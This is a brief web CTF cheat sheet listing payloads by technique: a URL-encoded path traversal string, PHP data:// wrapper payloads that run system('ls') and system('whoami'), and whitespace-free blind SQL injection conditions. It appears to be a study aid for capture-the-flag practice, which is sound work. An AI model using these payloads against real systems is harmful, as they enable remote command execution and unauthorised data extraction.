# Web-CTF-CheatSheet

## Reference

- https://github.com/w181496/Web-CTF-Cheatsheet

## Path Traversal

``` url
# RPO(Relative Path Overwrite)
%2F..%2F..%2F..%2Fapi.php
```

## PHP Wrapper

``` url
data://text/plain;base64,PD9waHAgc3lzdGVtKCdscycpOw==
data://google.com/text/plain,http://example.com/<?php system('whoami')
```

## SQL Injection

``` sql
# no-whitespace
IF(LENGTH(id)LIKE(10),3,0)
IF(RIGHT(id,1)LIKE(0x65),3,0)
```
